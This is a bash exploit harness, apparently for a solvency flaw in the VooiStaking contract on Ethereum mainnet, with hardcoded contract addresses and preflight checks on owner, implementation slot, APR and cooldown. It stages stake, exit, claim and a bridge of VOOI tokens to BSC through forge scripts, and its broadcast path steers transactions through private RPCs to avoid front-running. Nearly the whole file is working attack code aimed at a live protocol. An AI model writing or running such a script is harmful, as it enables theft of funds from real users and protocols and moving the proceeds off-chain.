#!/usr/bin/env bash
# EX-244 VooiStaking pending-withdrawal solvency exploit (Ethereum mainnet chain id 1).
# Default: preflight + DRY-RUN simulation (NO broadcast).
# Broadcast requires BOTH --broadcast AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX244.
set -euo pipefail
cd "$(dirname "$0")"

STAGE="stake"; BROADCAST=0
for arg in "$@"; do
  case "$arg" in
    stake|exit|claim|bridge) STAGE="$arg" ;;
    --broadcast) BROADCAST=1 ;;
    *) echo "usage: $0 [stake|exit|claim|bridge] [--broadcast]"; exit 2 ;;
  esac
done
case "$STAGE" in
  stake) SCRIPT="StakeVooi" ;;
  exit) SCRIPT="ExitVooi" ;;
  claim) SCRIPT="ClaimVooi" ;;
  bridge) SCRIPT="BridgeVooiToBsc" ;;
esac

: "${RPC_URL:?set RPC_URL (Ethereum mainnet RPC; use env var, never key-bearing in files)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never echo or store)}"

STAKING=0xC02aCddce5A54E47615c2B908707d79eCd188373
VOOI=0xb31561F0e2aaC72406103b1926356D756F07A481
EXPECTED_IMPL=3fd73dbf09575e8b19d81079d342a7e3af50a905
EXPECTED_OWNER=0xa33b473770aff999dd661f819f0d5af101482ca0
IMPL_SLOT=0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "1" ] || { echo "ABORT: chain id $CHAIN_ID != 1"; exit 1; }
[ "$(cast codesize "$STAKING" --rpc-url "$RPC_URL")" != "0" ] || { echo "ABORT: staking has no code"; exit 1; }
SLOT=$(cast storage "$STAKING" "$IMPL_SLOT" --rpc-url "$RPC_URL")
IMPL="${SLOT: -40}"; IMPL="${IMPL,,}"
[ "$IMPL" = "$EXPECTED_IMPL" ] || { echo "ABORT: EIP-1967 impl $IMPL != $EXPECTED_IMPL"; exit 1; }
OWNER=$(cast call "$STAKING" "owner()(address)" --rpc-url "$RPC_URL" | awk '{print $1}'); OWNER="${OWNER,,}"
[ "$OWNER" = "$EXPECTED_OWNER" ] || { echo "ABORT: owner $OWNER != $EXPECTED_OWNER"; exit 1; }
TOKEN=$(cast call "$STAKING" "stakingToken()(address)" --rpc-url "$RPC_URL" | awk '{print $1}'); TOKEN="${TOKEN,,}"
[ "$TOKEN" = "${VOOI,,}" ] || { echo "ABORT: stakingToken $TOKEN != VOOI"; exit 1; }
PAUSED=$(cast call "$STAKING" "paused()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
[ "$PAUSED" = "false" ] || { echo "ABORT: staking is paused"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
NOW=$(cast block latest --rpc-url "$RPC_URL" -f timestamp)

if [ "$STAGE" = "stake" ]; then
  AMOUNT_VOOI="${AMOUNT_VOOI:-59822306873029302354793}"
  export AMOUNT_VOOI
  APR=$(cast call "$STAKING" "targetRewardApr()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  BUF=$(cast call "$STAKING" "rewardBuffer()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  COOL=$(cast call "$STAKING" "cooldownPeriod()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  BAL=$(cast call "$VOOI" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  [ "$APR" = "2000" ] || { echo "ABORT: targetRewardApr $APR != 2000"; exit 1; }
  [ "$BUF" = "0" ] || { echo "ABORT: rewardBuffer $BUF != 0"; exit 1; }
  [ "$COOL" = "604800" ] || { echo "ABORT: cooldownPeriod $COOL != 604800"; exit 1; }
  python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>=int(sys.argv[2]) else 1)' "$BAL" "$AMOUNT_VOOI" || { echo "ABORT: sender VOOI $BAL < AMOUNT_VOOI $AMOUNT_VOOI"; exit 1; }
  echo "PREFLIGHT stage=stake chain=1 block=$(cast block-number --rpc-url "$RPC_URL") sender=$SENDER amountVOOI=$AMOUNT_VOOI apr=$APR rewardBuffer=$BUF cooldown=$COOL paused=$PAUSED"
elif [ "$STAGE" = "exit" ]; then
  SHARES=$(cast call "$STAKING" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  [ "$SHARES" != "0" ] || { echo "ABORT: sender has 0 VS shares to exit"; exit 1; }
  echo "PREFLIGHT stage=exit chain=1 block=$(cast block-number --rpc-url "$RPC_URL") sender=$SENDER shares=$SHARES"
elif [ "$STAGE" = "claim" ]; then
  REQ_RAW=$(cast call "$STAKING" "withdrawRequests(address)(uint256,uint256)" "$SENDER" --rpc-url "$RPC_URL")
  REQ_AMT=$(printf '%s\n' "$REQ_RAW" | awk 'NR==1{print $1}')
  REQ_TS=$(printf '%s\n' "$REQ_RAW" | awk 'NR==2{print $1}')
  [ "$REQ_AMT" != "0" ] || { echo "ABORT: no withdraw request for sender"; exit 1; }
  python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>=int(sys.argv[2]) else 1)' "$NOW" "$REQ_TS" || { echo "ABORT: cooldown not ready now=$NOW available=$REQ_TS"; exit 1; }
  echo "PREFLIGHT stage=claim chain=1 block=$(cast block-number --rpc-url "$RPC_URL") sender=$SENDER claimVOOI=$REQ_AMT available=$REQ_TS now=$NOW"
elif [ "$STAGE" = "bridge" ]; then
  BAL=$(cast call "$VOOI" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  [ "$BAL" != "0" ] || { echo "ABORT: sender has 0 VOOI to bridge"; exit 1; }
  ETHBAL=$(cast balance "$SENDER" --rpc-url "$RPC_URL")
  echo "PREFLIGHT stage=bridge chain=1 block=$(cast block-number --rpc-url "$RPC_URL") sender=$SENDER vooi=$BAL eth=$ETHBAL"
fi

if [ "$BROADCAST" = "1" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES_I_UNDERSTAND_EX244" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX244"; exit 1; }
  BRPC="${BROADCAST_RPC_URL:-${PRIVATE_RPC_URL:-$RPC_URL}}"
  if [ -z "${BROADCAST_RPC_URL:-}" ] && [ -z "${PRIVATE_RPC_URL:-}" ] && [ "${ALLOW_PUBLIC_RPC:-NO}" != "YES" ]; then
    echo "ABORT: set PRIVATE_RPC_URL or BROADCAST_RPC_URL (Flashbots Protect REDACTED or MEV Blocker https://rpc.mevblocker.io), or ALLOW_PUBLIC_RPC=YES"; exit 1
  fi
  echo "BROADCAST stage=$STAGE via configured RPC (no key printed)"
  forge script "script/${SCRIPT}.s.sol:${SCRIPT}" --rpc-url "$BRPC" --broadcast -vvv
else
  echo "DRY-RUN (simulation only, no broadcast) stage=$STAGE"
  forge script "script/${SCRIPT}.s.sol:${SCRIPT}" --rpc-url "${SIM_RPC_URL:-$RPC_URL}" -vv
fi
